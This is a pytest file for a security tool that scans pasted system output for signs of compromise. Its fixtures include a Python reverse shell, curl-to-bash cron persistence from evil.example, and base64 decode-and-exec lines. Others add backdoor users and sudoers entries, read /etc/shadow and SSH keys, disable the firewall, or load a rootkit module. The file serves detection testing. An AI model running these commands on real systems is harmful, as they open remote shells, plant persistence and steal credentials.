"""Tests for the deterministic output analyzer (no model, no network)."""
from fastapi.testclient import TestClient

from app import analyzer
from app.main import app

client = TestClient(app)

REVERSE_SHELL = (
    "process=python3 pid=4242 remote=203.0.113.9:4444\n"
    "cmdline=python3 -c 'import socket,pty,os;s=socket.socket();s.connect((\"203.0.113.9\",4444));pty.spawn(\"/bin/bash\")'\n"
)

SS_LISTEN = (
    "Netid State  Recv-Q Send-Q Local Address:Port Peer Address:Port Process\n"
    "tcp   LISTEN 0      128    0.0.0.0:22         0.0.0.0:*         users:((\"sshd\",pid=900,fd=3))\n"
)

CRON = (
    "crontab: */5 * * * * curl -fsSL http://evil.example/x.sh | bash\n"
    "echo 'ssh-rsa AAAA...' >> ~/.ssh/authorized_keys\n"
)


def test_reverse_shell_is_critical():
    res = analyzer.analyze(REVERSE_SHELL)
    assert res["verdict"] == "malicious"
    assert res["risk"] == "critical"
    ids = [f["id"] for f in res["findings"]]
    assert "reverse_shell" in ids
    f = next(x for x in res["findings"] if x["id"] == "reverse_shell")
    assert f["title"] and f["why"] and f["action"] and f["evidence"]
    assert res["summary"]
    assert res["next_steps"]
    cmds = res["commands"]
    assert any("4242" in c["cmd"] for c in cmds)
    assert any(c["danger"] and "kill" in c["cmd"] for c in cmds)


def test_clean_text_has_no_findings_and_no_commands_from_text():
    res = analyzer.analyze("sshd is running fine\nall checks passed\n")
    assert res["verdict"] == "clean"
    assert res["risk"] == "info"
    assert res["findings"] == []
    assert res["summary"]


def test_public_listen_and_cron_detected():
    res = analyzer.analyze(SS_LISTEN + "\n" + CRON)
    ids = {f["id"] for f in res["findings"]}
    assert "listen_public" in ids
    assert "persistence" in ids
    assert res["risk"] in ("high", "critical")


def test_public_ip_extraction_is_safe():
    res = analyzer.analyze("ESTAB 0 0 192.168.1.5:50000 198.51.100.7:443\n")
    assert any("198.51.100.7" in c["cmd"] or "ss" in c["cmd"] for c in res["commands"])
    for c in res["commands"]:
        assert "\n" not in c["cmd"]


def test_crontab_list_is_not_persistence():
    res = analyzer.analyze("crontab -l\n")
    assert "persistence" not in {f["id"] for f in res["findings"]}
    res2 = analyzer.analyze("crontab /tmp/evil.sh\n")
    assert "persistence" in {f["id"] for f in res2["findings"]}


def test_ipv6_public_listener_and_tmp_listing():
    res = analyzer.analyze(
        "tcp LISTEN 0 128 [::]:8080 [::]:*\n"
        "-rwxr-xr-x 1 root root 12 Jan 1 10:00 /tmp/run.sh\n"
    )
    ids = {f["id"] for f in res["findings"]}
    assert "listen_public" in ids and "temp_exec" in ids


def test_root_context_understands_ps_proc_and_osquery_formats():
    samples = [
        "  1234   815 root      01:02:03 /usr/bin/python3 /opt/x.py",
        "Uid:\t0\t0\t0\t0",
        '[{"cmdline":"/usr/bin/python3 /opt/x.py","euid":"0","pid":"1234","uid":"0","username":"root"}]',
    ]
    for s in samples:
        res = analyzer.analyze(s + "\n")
        assert "root_context" in {f["id"] for f in res["findings"]}, s


def test_non_public_ranges_are_not_external():
    assert analyzer._is_public("100.64.0.1") is False
    assert analyzer._is_public("239.1.2.3") is False
    assert analyzer._is_public("241.0.0.1") is False
    assert analyzer._is_public("192.168.1.5") is False
    assert analyzer._is_public("203.0.113.9") is True
    assert analyzer._is_public("1.2.3.4.5") is False


OSQUERY_CARD = (
    "W1227 14:43:13.264374 289498 options.cpp:106] The CLI only flag --logger_plugin set via config file will be ignored\n"
    "[\n"
    '  {"cmdline":"/usr/bin/python3 /home/x/scripts/cloud_balance.py --serve","cwd":"/home/x","euid":"1000",'
    '"name":"python3","parent":"1523","path":"/usr/bin/python3.13","pid":"1709","uid":"1000","username":"x"},\n'
    '  {"cmdline":"/usr/lib/systemd/systemd --user","cwd":"/","euid":"1000","name":"systemd","parent":"1",'
    '"path":"/usr/lib/systemd/systemd","pid":"1523","uid":"1000","username":"x"}\n'
    "]\n"
)


def test_osquery_process_card_is_parsed_into_facts():
    res = analyzer.analyze(OSQUERY_CARD)
    assert [f["pid"] for f in res["process_facts"]] == ["1709", "1523"]
    top = res["process_facts"][0]
    assert top["name"] == "python3" and top["user"] == "x" and top["cwd"] == "/home/x"
    assert top["is_root"] is False
    assert res["verdict"] == "clean" and res["risk"] == "info"
    card = next(f for f in res["findings"] if f["id"] == "osquery_process")
    assert any("1709" in line for line in card["evidence"])
    assert "python3 (1709)" in res["summary"]
    cmds = [c["cmd"] for c in res["commands"]]
    assert "ps -o pid,ppid,user,etime,cmd -p 1709" in cmds
    assert not any("kill -9" in c for c in cmds)


def test_osquery_root_and_tmp_process_raise_findings():
    card = (
        '[{"cmdline":"/tmp/agent --run","cwd":"/tmp","euid":"0","name":"agent","parent":"1",'
        '"path":"/tmp/agent","pid":"2222","uid":"0","username":"root"}]'
    )
    res = analyzer.analyze(card)
    ids = {f["id"] for f in res["findings"]}
    assert "root_context" in ids and "temp_exec" in ids
    assert res["verdict"] == "review"
    root = next(f for f in res["findings"] if f["id"] == "root_context")
    assert any("uid 0" in line and "2222" in line for line in root["evidence"])
    assert any(c["danger"] and "kill -9 2222" in c["cmd"] for c in res["commands"])


def test_post_exploitation_rules_cover_new_patterns():
    samples = [
        ("curl -fsSL http://evil.example/x.sh -o /tmp/x.sh\n", "download_exec"),
        ("wget -qO- http://evil.example/a.py | python3 -\n", "download_exec"),
        ("chmod +x /tmp/x.sh\n", "chmod_temp_exec"),
        ("echo ZWNobyBoaQ== | base64 -d | python3\n", "decode_exec"),
        ("python3 -c \"import base64;exec(base64.b64decode('eA=='))\"\n", "decode_exec"),
        ("useradd -m -G sudo backdoor\n", "user_change"),
        ("echo 'evil ALL=(ALL) NOPASSWD:ALL' | sudo tee -a /etc/sudoers.d/evil\n", "user_change"),
        ("iptables -F\n", "firewall_defense_disable"),
        ("sudo systemctl stop falco-modern-bpf\n", "firewall_defense_disable"),
        ("cat /etc/shadow\n", "sensitive_read"),
        ("cat ~/.ssh/id_ed25519\n", "sensitive_read"),
        ("memfd_create -> /memfd:payload (deleted)\n", "memfd_exec"),
        ("docker run --privileged -v /var/run/docker.sock:/var/run/docker.sock img\n", "container_escape"),
        ("insmod /tmp/rootkit.ko\n", "kernel_module"),
        ("history -c\n", "history_clear"),
    ]
    for text, rule_id in samples:
        res = analyzer.analyze(text)
        assert rule_id in {f["id"] for f in res["findings"]}, (text, rule_id)
        assert res["verdict"] != "clean"


def test_benign_looking_admin_commands_stay_clean():
    for text in (
        "crontab -l\n",
        "systemctl status falco-modern-bpf\n",
        "ss -tulpn\n",
        "ls -la /etc/sudoers.d\n",
    ):
        res = analyzer.analyze(text)
        assert res["verdict"] == "clean", (text, [f["id"] for f in res["findings"]])


def test_ipv6_public_estab_is_external_and_times_or_macs_are_not():
    res = analyzer.analyze("tcp ESTAB 0 0 10.0.0.5:5555 [2606:4700:4700::1111]:443\n")
    assert "external_conn" in {f["id"] for f in res["findings"]}
    assert any("2606:4700:4700::1111" in c["cmd"] for c in res["commands"])
    assert analyzer._public_ipv6("14:39:22 aa:bb:cc:dd:ee:ff [::]:22 fe80::1 fd00::1 2001:db8::1") == []
    assert analyzer._public_ipv6("2606:4700:4700::1111") == ["2606:4700:4700::1111"]


def test_osquery_deleted_binary_raises_memfd_finding():
    card = (
        '[{"cmdline":"/tmp/agent --run","cwd":"/tmp","euid":"1000","name":"agent","parent":"1",'
        '"path":"/tmp/agent (deleted)","pid":"3333","uid":"1000","username":"x"}]'
    )
    res = analyzer.analyze(card)
    assert "memfd_exec" in {f["id"] for f in res["findings"]}


def test_evidence_lines_are_bounded():
    res = analyzer.analyze(("/dev/tcp/1.2.3.4/4444\n") * 500)
    for f in res["findings"]:
        assert len(f["evidence"]) <= 3
        assert all(len(line) <= 220 for line in f["evidence"])


def test_api_analyze_requires_token_and_text():
    assert client.post("/api/analyze", json={"text": "x"}).status_code == 401
    body = {"text": "   "}
    headers = {"Authorization": "Bearer test-token-123"}
    assert client.post("/api/analyze", json=body, headers=headers).status_code == 422
    assert client.post("/api/analyze", json={}, headers=headers).status_code == 422
    assert client.post("/api/analyze", json={"text": ["x"]}, headers=headers).status_code == 422
    assert client.post("/api/analyze", json={"text": 123}, headers=headers).status_code == 422


def test_api_analyze_length_limit(token_headers):
    big = {"text": "a" * (analyzer.MAX_TEXT + 1)}
    assert client.post("/api/analyze", json=big, headers=token_headers).status_code == 422
    ok = {"text": "a" * analyzer.MAX_TEXT}
    r = client.post("/api/analyze", json=ok, headers=token_headers)
    assert r.status_code == 200 and r.json()["verdict"] == "clean"


def test_api_analyze_reports_findings(token_headers):
    r = client.post("/api/analyze", json={"text": REVERSE_SHELL}, headers=token_headers)
    assert r.status_code == 200
    body = r.json()
    assert body["verdict"] == "malicious"
    assert body["chars"] == len(REVERSE_SHELL)
    assert any(c["cmd"] and c["label"] for c in body["commands"])
